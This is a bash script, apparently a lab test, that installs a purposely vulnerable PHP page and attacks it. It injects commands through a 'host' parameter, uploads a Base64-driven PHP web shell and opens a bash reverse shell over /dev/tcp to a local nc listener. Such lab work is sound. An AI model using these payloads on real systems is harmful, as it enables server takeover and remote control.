# Breaks into a page that lets everybody run commands, which attack.sh puts there itself.
set -euo pipefail
trap 'echo "stopped at line $LINENO"; cat /tmp/shell 2>/dev/null' ERR
site=http://shop.example/tools
sudo install -d -o www-data -g www-data /var/www/html/tools
sudo install -m 644 website/hole.php /var/www/html/tools/hole.php
has() { grep -q -- "$1" /tmp/answer || { echo "want $1, got:"; cat /tmp/answer; exit 1; }; }
# In the address, where the log of the web server shows it
curl -sS -o /tmp/answer "$site/hole.php?host=127.0.0.1;whoami"
has www-data
# In a form, where it doesn't
curl -sS -o /tmp/answer --data-urlencode 'host=127.0.0.1;id' "$site/hole.php"
has uid=33
# A web shell, which gets its commands in Base64
echo '<?php system(base64_decode($_GET["c"]));' >/tmp/picture.php
curl -sS -o /tmp/answer -F 'file=@/tmp/picture.php' "$site/hole.php"
has saved
curl -sS -o /tmp/answer "$site/uploads/picture.php?c=aWQ="
has uid=33
# A shell that connects to the attacker, who is on the same machine here
(sleep 2; echo 'echo in the shell of $(whoami)'; sleep 2) | timeout 10 nc -l 127.0.0.1 4444 >/tmp/shell 2>&1 &
sleep 1
curl -sS -m 8 -o /dev/null --data-urlencode "host=127.0.0.1;bash -c 'bash -i >& /dev/tcp/127.0.0.1/4444 0>&1'" "$site/hole.php" || true
wait
grep -q 'in the shell of www-data' /tmp/shell
echo "ran whoami and id, opened a web shell, and got a shell"
